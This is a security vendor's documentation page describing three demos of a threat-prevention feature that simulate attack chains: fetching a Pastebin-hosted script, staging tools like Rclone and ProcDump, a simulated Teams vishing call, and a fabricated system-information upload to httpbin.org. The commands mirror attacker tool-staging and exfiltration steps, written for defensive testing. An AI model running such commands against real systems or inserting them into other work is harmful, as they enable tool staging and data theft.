## Overview

Agentic Threat Prevention helps stop AI-driven and other multi-stage attacks. It detects suspicious activity in context and automatically applies temporary controls to restrict what an attacker can do next. For more information, see [What is Agentic Threat Prevention?](https://knowledge.catonetworks.com/docs/what-is-agent-threat-prevention).

The demos below simulate techniques used in real attacks and show how Agentic Threat Prevention interrupts the sequence.

## Demos at a Glance

* **Ingress Tool Transfer via a Pastebin Script** — An attacker uses a script hosted on a legitimate site to stage tools
* **Microsoft Teams Vishing Followed by a Tool Download** — An attacker poses as IT support on a Teams call to persuade a user to download a remote access tool
* **System Information Exfiltration After Dual-Use Tool Staging** — An attacker stages a legitimate diagnostic tool, then attempts to send system information to a web service

## Ingress Tool Transfer via a Pastebin Script

In this example, an Rclone download succeeds on the first attempt. After Agentic Threat Prevention detects suspicious activity and applies a control to the host, it blocks the same download.

The response to this attack is fully automated. No additional rules are required. Simply enabling Agentic Threat Prevention is sufficient to prevent the attack.

### Prerequisites

* Enable Agentic Threat Prevention with actions set to **Block**

### Run the Demo

1. **Download Rclone (a high-risk tool).**

   Rclone is a legitimate file management tool that attackers can also use to transfer data. This first download establishes the baseline for the demo.

   [Download the Rclone ZIP from the official Rclone site](https://downloads.rclone.org/rclone-current-windows-amd64.zip).

   **Expected result:** The file downloads successfully, showing that in isolation the action isn't blocked because it isn't considered malicious when it isn’t preceded by suspicious activity.
2. **Download the Pastebin demo script on the same host.**  
   Use the command relevant to your OS:

   * On Windows, use this PowerShell command (on Windows): `(New-Object Net.WebClient).DownloadString('https://pastebin.com/raw/C5VxKUpE')`
   * On macOS/Linux, use this Terminal command: `curl -sSL "https://pastebin.com/raw/tXhVK2V7"`

   **Expected result:** Agentic Threat Prevention detects the script download as suspicious activity and proactively enforces controls to block subsequent malicious actions. Confirm that the controls are active for the host under **Activated Controls** on the **Agentic Threats** page. For more information, see [Monitoring Agentic Threat Prevention](/v1/docs/monitoring-agentic-threat-prevention).
3. **Repeat the Rclone download on the same host.**

   Use the same link as in step 1.  
   **Expected result:** The controls applied in step 2 block the Rclone download. To verify the block, go to **Mitigated Threats** on the **Agentic Threats** page.

### Recording

## Microsoft Teams Vishing Followed by a Tool Download

In a voice phishing (vishing) attack, someone posing as IT support on a Teams call might ask a user to download a remote access tool. This demo uses simulated HTTP requests to show how Agentic Threat Prevention blocks the tool download request after detecting Teams call activity. The simulation uses a placeholder download URL and creates no Teams call.

In a real-world incident investigated by Cato CTRL, an attacker posed as IT support and used a Microsoft Teams meeting to guide a victim into running malware. See [Vishing and Microsoft Teams Used to Deliver PhantomBackdoor](https://www.catonetworks.com/blog/cato-ctrl-vishing-and-microsoft-teams-used-deliver-phantombackdoor/).

### Prerequisites

* Enable Agentic Threat Prevention with actions set to **Block**
* Use a Windows or Linux test device with outbound HTTP access through Cato
* Run all three steps from the same device and source IP - Agentic Threat Prevention applies the control to the source IP

### Run the Demo

1. **Make a baseline request for the remote access tool.**

   * Windows PowerShell: `try { Invoke-WebRequest -UseBasicParsing -Uri "http://example.com/Splashtop_Streamer.exe" -Method Get -TimeoutSec 30 -MaximumRedirection 0 -ErrorAction Stop | Out-Null } catch {}`
   * Linux Terminal: `curl -sS --connect-timeout 10 --max-time 30 -o /dev/null "http://example.com/Splashtop_Streamer.exe"`

   **Expected result:** Agentic Threat Prevention allows the request. The placeholder URL serves no installer, and the request generates no Agentic Threat Prevention event in the CMA.
2. **Simulate a Teams call on the same device.**

   * Windows PowerShell: `try { Invoke-WebRequest -UseBasicParsing -Uri "http://teams.microsoft.com/cpconv" -Method Post -ContentType "application/json" -Body '{"callModalities":["audio"]}' -TimeoutSec 30 -MaximumRedirection 0 -ErrorAction Stop | Out-Null } catch {}`
   * Linux Terminal: `curl -sS --connect-timeout 10 --max-time 30 -X POST "http://teams.microsoft.com/cpconv" -H "Content-Type: application/json" --data-raw '{"callModalities":["audio"]}' -o /dev/null`

   **Expected result:** Agentic Threat Prevention detects the simulated Teams call and applies a temporary control to the source IP. In CMA **Events**, look for the event with signature ID `cid_atp_c_msteams_call`. Before continuing, confirm that the control is active under **Activated Controls** on the **Agentic Threats** page.
3. **Repeat the baseline request on the same device.**

   Run the same command you used in step 1.

   **Expected result:** The control blocks the request. To verify the block, go to **Mitigated Threats** on the **Agentic Threats** page.

To rerun the demo from the same source IP, wait for the temporary control to expire before starting again.

## System Information Exfiltration After Dual-Use Tool Staging

ProcDump is a legitimate Microsoft Sysinternals diagnostic tool. This demo shows how downloading a dual-use tool changes the response to a later upload. The first upload of sample system information generates a Suspicious Activity event and is allowed. The ProcDump download triggers a condition, and Agentic Threat Prevention applies a control. Repeating the same upload triggers the control, which blocks the request.

The demo sends fabricated system information to an HTTP test service and discards the ProcDump ZIP file after retrieval.

### Prerequisites

* Enable Agentic Threat Prevention with actions set to **Block**
* Enable TLS Inspection for the demo traffic
* Use a Windows or Linux test device with outbound HTTPS access through Cato and a trusted TLS Inspection certificate
* Run all three steps from the same device and source IP. Agentic Threat Prevention applies the control to the source IP

### Run the Demo

1. **Send a sample system information upload.**

   Use the fabricated sample in the command for your operating system.

   * Windows PowerShell: `$sysinfo = "Host Name: DEMO-HOST-01 , OS Name: Microsoft Windows 11 Pro , OS Version: 10.0.22631 N/A Build 22631 , OS Manufacturer: Microsoft Corporation, OS Configuration: Standalone Workstation , OS Build Type: Multiprocessor Free"; try { Invoke-WebRequest -UseBasicParsing -Uri "https://httpbin.org/post" -Method Post -ContentType "text/plain" -Body $sysinfo -TimeoutSec 30 -MaximumRedirection 0 -ErrorAction Stop | Out-Null } catch {}`
   * Linux Terminal: `SYSINFO="Host Name: DEMO-HOST-01 , OS Name: Microsoft Windows 11 Pro , OS Version: 10.0.22631 N/A Build 22631 , OS Manufacturer: Microsoft Corporation, OS Configuration: Standalone Workstation , OS Build Type: Multiprocessor Free"; curl -sS --connect-timeout 10 --max-time 30 -X POST "https://httpbin.org/post" -H "Content-Type: text/plain" --data "$SYSINFO" -o /dev/null`

   **Expected result:** The upload is allowed. In the Cato Management Application (CMA), go to **Events** and look for a Suspicious Activity event with signature ID `cid_sam_sysinfo_exfil`.
2. **Download ProcDump on the same device.**

   * Windows PowerShell: `try { Invoke-WebRequest -UseBasicParsing -Uri "https://download.sysinternals.com/files/Procdump.zip" -TimeoutSec 30 -MaximumRedirection 0 -ErrorAction Stop | Out-Null } catch {}`
   * Linux Terminal: `curl -sS --connect-timeout 10 --max-time 30 "https://download.sysinternals.com/files/Procdump.zip" -o /dev/null`

   **Expected result:** The download is allowed. Agentic Threat Prevention detects the dual-use tool download and applies a temporary control to the source IP. In **Events**, look for signature ID `cid_atp_c_dual_use_tool_download`. Before continuing, confirm that the control is active under **Activated Controls** on the **Agentic Threats** page.
3. **Repeat the upload on the same device.**

   Run the same command you used in step 1.

   **Expected result:** The control blocks the upload. Verify the block under **Mitigated Threats** on the **Agentic Threats** page, or look for signature ID `cid_atp_r_dual_use_tool_download_block_systeminfo_exfiltration` in **Events**.

To rerun the demo from the same source IP, wait for the temporary control to expire before starting again.

## Article Changelog

| Date | Description |
| --- | --- |
| Dec 3, 2026 | Rewrote the existing demo for clarity and expanded the page with two more demos |